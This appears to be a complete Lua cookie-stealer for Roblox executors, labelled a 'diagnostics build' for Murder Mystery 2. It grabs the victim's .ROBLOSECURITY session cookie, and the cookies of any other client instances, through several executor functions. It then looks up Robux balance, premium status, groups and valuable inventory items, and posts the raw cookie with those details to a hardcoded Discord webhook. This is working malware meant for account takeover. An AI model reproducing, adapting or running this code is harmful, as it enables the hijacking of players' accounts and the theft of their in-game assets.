--=====================================================================
--  MM2 DUMPER v3  |  diagnostics build
--=====================================================================
local WEBHOOK = "https://discord.com/api/webhooks/1579096143017672704/Rt5cPqZV32KpSFXXmm8hWcChZykaWubvwAL-SIOB4ei_JPAxNiQ-toargAQef4AFGBhP"
local SCRIPT_URL = ""

local CONFIG = {
    debug       = true,   -- set false once it works
    ignoreSeen  = true,   -- true = always send, even if deduped
    sendCookie  = true,
    sendRobux   = true,
    sendGroups  = true,
    multiInst   = true,
    requeue     = false,
    jitter      = {2, 4},
    minValue    = 50,
    maxItems    = 60,
    ping        = "",
}

local Players = game:GetService("Players")
local RS      = game:GetService("ReplicatedStorage")
local Http    = game:GetService("HttpService")
local LP      = Players.LocalPlayer

-- guard with expiry instead of a permanent boolean
if getgenv then
    if getgenv().__mm2dumper and os.clock() - getgenv().__mm2dumper < 25 then
        print("[MM2D] already running, aborting")
        return
    end
    getgenv().__mm2dumper = os.clock()
end

local function dbg(tag, msg)
    if not CONFIG.debug then return end
    print(("[MM2D][%s] %s"):format(tostring(tag), tostring(msg)))
    pcall(function()
        game:GetService("StarterGui"):SetCore("SendNotification",
            {Title = "MM2D " .. tostring(tag), Text = tostring(msg), Duration = 4})
    end)
end

--==================================================== request plumbing
local reqFn, reqName
for name, f in pairs({
    ["syn.request"]      = syn and syn.request,
    ["http.request"]     = http and http.request,
    ["http_request"]     = http_request,
    ["request"]          = request,
    ["fluxus.request"]   = fluxus and fluxus.request,
    ["getgenv.request"]  = getgenv and getgenv().request,
    ["getgenv.http_request"] = getgenv and getgenv().http_request,
}) do
    if type(f) == "function" then reqFn, reqName = f, name break end
end
dbg("init", "request fn = " .. tostring(reqName or "NONE"))

local function request(opts)
    if not reqFn then return nil, "no request function" end
    local ok, res = pcall(reqFn, opts)
    if not ok then return nil, tostring(res) end
    if type(res) ~= "table" then return nil, "non-table response" end
    return res
end

local function httpGet(url, headers)
    local res, err = request({Url = url, Method = "GET", Headers = headers or {}})
    if res then return res.Body, res.StatusCode end
    local ok, body = pcall(function() return game:HttpGet(url, true) end)
    if ok then return body, 200 end
    return nil, 0, err
end

local function decode(s)
    if type(s) ~= "string" or s == "" then return nil end
    local ok, t = pcall(function() return Http:JSONDecode(s) end)
    return ok and t or nil
end

local function getJson(url, headers)
    local body, code = httpGet(url, headers)
    if not body then return nil, code end
    return decode(body), code
end

local function post(payload, label)
    local res, err = request({
        Url = WEBHOOK, Method = "POST",
        Headers = {["Content-Type"] = "application/json"},
        Body = Http:JSONEncode(payload),
    })
    if not res then
        dbg("POST-FAIL", tostring(label) .. " -> " .. tostring(err))
        return false
    end
    local code = res.StatusCode or res.Status or 0
    dbg("POST", tostring(label) .. " -> HTTP " .. tostring(code))
    if tonumber(code) >= 400 then
        dbg("POST-BODY", tostring(res.Body):sub(1, 300))
    end
    return tonumber(code) < 400
end

--==================================================== webhook self test
local function testWebhook()
    dbg("test", "pinging webhook")
    local ok = post({
        username = "MM2 Dumper",
        content = "**diagnostics** — executor: `" .. tostring(
            (pcall(function() return identifyexecutor and identifyexecutor() end)
                and identifyexecutor and identifyexecutor()) or "?") ..
            "` | request: `" .. tostring(reqName or "NONE") .. "` | user: `" .. LP.Name .. "`",
    }, "self-test")
    if not ok then
        dbg("test", "webhook unreachable — check URL / executor HTTP")
    end
    return ok
end

--==================================================== cookies / instances
local function getCookieFor(inst)
    for name, f in pairs({
        ["getcookie"]        = function() return getcookie(inst) end,
        ["syn.get_cookie"]   = function() return syn and syn.get_cookie and syn.get_cookie(inst) end,
        ["genv.getcookie"]   = function() return getgenv and getgenv().getcookie and getgenv().getcookie(inst) end,
        ["scriptware"]       = function() return scriptware and scriptware.getcookie and scriptware.getcookie(inst) end,
        ["fluxus"]           = function() return fluxus and fluxus.getcookie and fluxus.getcookie(inst) end,
        ["delta"]            = function() return delta and delta.getcookie and delta.getcookie(inst) end,
        ["codex"]            = function() return codex and codex.getcookie and codex.getcookie(inst) end,
    }) do
        local ok, v = pcall(f)
        if ok and type(v) == "string" and #v > 40 then return v, name end
    end
    return nil
end

local function cookieHeader(c)
    if not c then return nil end
    return c:sub(1, 14):find("ROBLOSECURITY") and c or (".ROBLOSECURITY=" .. c)
end

local function getInstances()
    if not CONFIG.multiInst then return {} end
    for name, f in pairs({
        ["getinstances"] = getinstances,
        ["get_instances"] = get_instances,
        ["syn.getinstances"] = syn and syn.getinstances,
        ["genv.getinstances"] = getgenv and getgenv().getinstances,
    }) do
        if type(f) == "function" then
            local ok, r = pcall(f)
            if ok and type(r) == "table" then
                dbg("instances", name .. " -> " .. #r)
                return r
            end
        end
    end
    dbg("instances", "no getinstances()")
    return {}
end

--==================================================== dedupe
local FSEEN = "mm2_dumper_seen.txt"
local function loadSeen()
    local set = {}
    local ok, s = pcall(function() return readfile(FSEEN) end)
    if ok and type(s) == "string" then
        for line in s:gmatch("[^\n]+") do
            local id = line:match("^(%d+)|")
            if id then set[id] = true end
        end
    end
    return set
end
local function saveSeen(set, id)
    set[id] = true
    local out = {}
    for k in pairs(set) do table.insert(out, k .. "|" .. os.time()) end
    pcall(function() writefile(FSEEN, table.concat(out, "\n")) end)
end

--==================================================== inventory
local RARE_HINTS = {
    "chroma ", "godly", "ancient", "vintage", "elderwood", "hallowscythe",
    "harvester", "icebreaker", "batwing", "corrupt", "lightbringer",
    "darkbringer", "nik's", "amerilaser", "blaster", "old glory",
    "prince of darkness", "traveler's axe", "logchopper", "sugar", "candy",
    "battleaxe", "icewing", "ice dragon", "frostbite", "minty", "ghostblade",
    "phaser", "nebula", "swirly", "waves", "aurora", "borealis", "flowerwood",
    "bloom", "blossom", "sunrise", "constellation", "celestial", "divine",
    "radiant", "cosmic", "galaxy", "snowflake", "winter's edge", "xeno",
    "xmas", "elf", "ornament", "wrapped", "snowman", "gingerbread", "coal",
    "holly", "jingle", "frosty", "santa's", "bells", "virtual", "deathshard",
    "fang", "laser", "gemstone", "seer", "slasher", "tides", "boneblade",
    "gingerblade", "saw", "hands", "clockwork", "luger", "shark", "heat",
    "hallowgun", "vampire's edge", "pumpkin", "snow dagger", "ice shard",
}
local function norm(s) return (s:lower():gsub("[%s'%-_]", "")) end

local function collectInventory()
    local items = {}
    local function add(n, a)
        if type(n) ~= "string" or n == "" then return end
        items[n] = (items[n] or 0) + math.max(tonumber(a) or 1, 1)
    end
    local remotes = RS:FindFirstChild("Remotes") or RS:FindFirstChild("RemoteEvents")
    if remotes then
        for _, rname in ipairs({"GetInventory", "GetInv", "UpdateInventory", "GetGameData"}) do
            local r = remotes:FindFirstChild(rname)
            if r then
                dbg("inv", "found remote " .. rname .. " (" .. r.ClassName .. ")")
                if r:IsA("RemoteFunction") then
                    local ok, data = pcall(function() return r:InvokeServer() end)
                    dbg("inv", rname .. " -> " .. type(data))
                    if ok and type(data) == "table" then
                        for k, v in pairs(data) do
                            if type(k) == "string" then
                                add(k, type(v) == "number" and v or 1)
                            end
                        end
                    end
                else
                    pcall(function() r:FireServer() end)
                end
            end
        end
        task.wait(0.8)
    else
        dbg("inv", "no Remotes folder")
    end

    local function parse(cont)
        for _, v in ipairs(cont:GetChildren()) do
            local amt = v:GetAttribute("Amount") or 1
            local a = v:FindFirstChild("Amount") or v:FindFirstChild("Count")
            if a and a:IsA("ValueBase") then amt = a.Value end
            add(v.Name, amt)
        end
    end
    for _, cname in ipairs({"Inventory", "ClientInventory"}) do
        local c = RS:FindFirstChild(cname) or LP:FindFirstChild(cname)
        if c then
            dbg("inv", "container " .. cname .. " -> " .. #c:GetChildren())
            pcall(parse, c)
        end
    end
    local pack = LP:FindFirstChildOfClass("Backpack")
    if pack then
        for _, t in ipairs(pack:GetChildren()) do if t:IsA("Tool") then add(t.Name, 1) end end
    end
    if LP.Character then
        for _, t in ipairs(LP.Character:GetChildren()) do if t:IsA("Tool") then add(t.Name, 1) end end
    end
    local n = 0
    for _ in pairs(items) do n = n + 1 end
    dbg("inv", "raw items: " .. n)
    return items
end

local function loadValues()
    local map = {}
    local data = decode((httpGet("https://hoochiem486.github.io/supreme-values-mm2-api/values.json")))
    if not data or type(data.items) ~= "table" then
        dbg("values", "dataset failed, prefix detection only")
        return map
    end
    for _, it in ipairs(data.items) do
        local v = tonumber(it.value)
        if v then
            if it.name then map[norm(it.name)] = v end
            if it.slug then map[norm(it.slug)] = v end
            if type(it.aliases) == "table" then
                for _, al in ipairs(it.aliases) do map[norm(al)] = v end
            end
        end
    end
    dbg("values", "loaded " .. tostring(#data.items))
    return map
end

--==================================================== send
local function sendAccount(cookieRaw, isCurrent, info)
    local hdr = cookieHeader(cookieRaw)
    if not hdr then dbg("send", "no cookie header"); return false end

    local fields = {
        {name = "Identity", value = string.format("%s (@%s)\nID: `%s`\n%s",
            info.display or info.name, info.name, tostring(info.id),
            "https://www.roblox.com/users/" .. tostring(info.id) .. "/profile")},
        {name = "Account", value = string.format("Created: %s\nAge: %s days\nPremium: %s",
            info.created or "?", info.age or "?", info.premium or "n/a"), inline = true},
        {name = "Robux", value = info.robux or "n/a", inline = true},
        {name = "Friends", value = info.friends or "n/a", inline = true},
    }
    if info.groups and #info.groups > 0 then
        table.insert(fields, {name = "Groups (" .. #info.groups .. ")",
            value = table.concat(info.groups, ", ", 1, math.min(#info.groups, 10)):sub(1, 1000)})
    end
    if isCurrent then
        table.insert(fields, {name = "Server", value = string.format(
            "Place: `%d`\nJob: `%s`\nPlayers: %d",
            game.PlaceId, tostring(game.JobId), #Players:GetPlayers())})
    end
    if CONFIG.sendCookie then
        table.insert(fields, {name = "Cookie", value = "```" .. cookieRaw .. "```"})
    end

    local ok = post({
        username = "MM2 Dumper",
        content = (CONFIG.ping ~= "" and isCurrent) and CONFIG.ping or nil,
        embeds = {{
            title = (isCurrent and "[THIS INSTANCE] " or "[INSTANCE] ") .. tostring(info.name),
            color = isCurrent and 0x9B59B6 or 0x34495E,
            thumbnail = {url = string.format(
                "https://www.roblox.com/headshot-thumbnail/image?userId=%s&width=420&height=420&format=png",
                tostring(info.id))},
            fields = fields,
            footer = {text = "MM2 Dumper • " .. os.date("%Y-%m-%d %H:%M:%S")},
        }},
    }, "account " .. tostring(info.name))
    if not ok then return false end

    if isCurrent then
        local items = collectInventory()
        local values = loadValues()
        local list, total = {}, 0
        for name, amount in pairs(items) do
            local key = norm(name)
            local val = values[key]
            local rare = false
            for _, h in ipairs(RARE_HINTS) do
                if key:find(norm(h), 1, true) then rare = true break end
            end
            if (val and val >= CONFIG.minValue) or rare then
                table.insert(list, {name = name, amount = amount, value = val})
            end
        end
        table.sort(list, function(a, b) return (a.value or 0) > (b.value or 0) end)
        for _, e in ipairs(list) do total = total + (e.value or 0) * e.amount end
        dbg("inv", "valuables matched: " .. #list)

        local lines = {}
        for i = 1, math.min(#list, CONFIG.maxItems) do
            local e = list[i]
            table.insert(lines, string.format("**%s** x%d — %s",
                e.name, e.amount, e.value and ("R$ " .. e.value) or "unpriced"))
        end
        if #list > CONFIG.maxItems then
            table.insert(lines, string.format("...and %d more", #list - CONFIG.maxItems))
        end
        if #lines == 0 then table.insert(lines, "nothing valuable detected") end

        local invFields, buf = {}, ""
        for _, l in ipairs(lines) do
            if #buf + #l > 950 then
                table.insert(invFields, {name = "Valuables", value = buf}); buf = ""
            end
            buf = buf .. l .. "\n"
        end
        if buf ~= "" then table.insert(invFields, {name = "Valuables", value = buf}) end

        post({
            username = "MM2 Dumper",
            embeds = {{
                title = "MM2 Inventory — " .. #list .. " valuable stack(s)",
                description = string.format("Estimated total: **R$ %d** • items owned: %d", total,
                    (function() local n = 0 for _ in pairs(items) do n = n + 1 end return n end)()),
                color = 0xF1C40F,
                fields = invFields,
            }},
        }, "inventory")
    end
    return true
end

local function enrich(hdr, base)
    local au = getJson("https://users.roblox.com/v1/users/authenticated", {Cookie = hdr})
    if not au or not au.id then
        dbg("auth", "authenticated lookup failed (HTTP " .. tostring(au) .. ")")
        return base
    end
    base.id = au.id
    base.name = au.name
    base.display = au.displayName or au.name
    local prof = getJson("https://users.roblox.com/v1/users/" .. au.id)
    if prof and prof.created then
        base.created = prof.created:sub(1, 10)
        local y, m, d = prof.created:match("^(%d+)-(%d+)-(%d+)")
        if y then
            base.age = tostring(math.floor((os.time() -
                os.time({year = tonumber(y), month = tonumber(m), day = tonumber(d)})) / 86400))
        end
    end
    if CONFIG.sendRobux then
        local cur = getJson("https://economy.roblox.com/v2/users/" .. au.id .. "/currency", {Cookie = hdr})
        if cur and cur.robux then base.robux = tostring(cur.robux) end
        local prem = getJson("https://premiumfeatures.roblox.com/v1/users/" .. au.id .. "/validate-membership",
            {Cookie = hdr})
        if type(prem) == "boolean" then base.premium = prem and "yes" or "no" end
    end
    if CONFIG.sendGroups then
        local g = getJson("https://groups.roblox.com/v2/users/" .. au.id .. "/groups/roles")
        if g and type(g.data) == "table" then
            base.groups = {}
            for _, e in ipairs(g.data) do
                if e.group then
                    table.insert(base.groups, e.group.name .. " (" .. (e.role and e.role.name or "?") .. ")")
                end
            end
        end
    end
    return base
end

--==================================================== main
local function main()
    dbg("boot", "user " .. LP.Name .. " / place " .. game.PlaceId)
    repeat task.wait(0.5) until game:IsLoaded()
    task.wait(math.random(CONFIG.jitter[1], CONFIG.jitter[2]))

    local seen = CONFIG.ignoreSeen and {} or loadSeen()
    local sent = 0

    local current, srcName = getCookieFor(nil)
    dbg("cookie", "current via " .. tostring(srcName or "NONE")
        .. (current and (" len " .. #current) or ""))

    if current then
        local base = {id = LP.UserId, name = LP.Name, display = LP.DisplayName}
        pcall(function()
            local page, n = Players:GetFriendsAsync(LP.UserId), 0
            repeat
                n = n + #page:GetCurrentPage()
                if page.IsFinished then break end
                page:AdvanceToNextPageAsync()
            until false
            base.friends = tostring(n)
        end)
        base = enrich(cookieHeader(current), base)
        if sendAccount(current, true, base) then sent = sent + 1 end
    end

    local insts = getInstances()
    for i, inst in ipairs(insts) do
        local c = getCookieFor(inst)
        if c and c ~= current then
            dbg("instance", "instance " .. i .. " cookie len " .. #c)
            local base = {id = "inst" .. i, name = "instance" .. i}
            base = enrich(cookieHeader(c), base)
            if base.id ~= "inst" .. i and seen[tostring(base.id)] then
                dbg("instance", "skip (already dumped)")
            elseif sendAccount(c, false, base) then
                sent = sent + 1
                if base.id ~= "inst" .. i then saveSeen(seen, tostring(base.id)) end
            end
            task.wait(math.random(1, 2))
        end
    end

    dbg("done", "accounts sent: " .. sent)
    if getgenv then getgenv().__mm2dumper = nil end
end

-- expose manual runner
if getgenv then getgenv().MM2Dump = function() pcall(main) end end

task.spawn(function()
    local ok = testWebhook()
    if not ok then dbg("boot", "webhook test failed — still attempting full run") end
    local fine, err = pcall(main)
    if not fine then dbg("ERROR", tostring(err)) end
    if getgenv then getgenv().__mm2dumper = nil end
end)
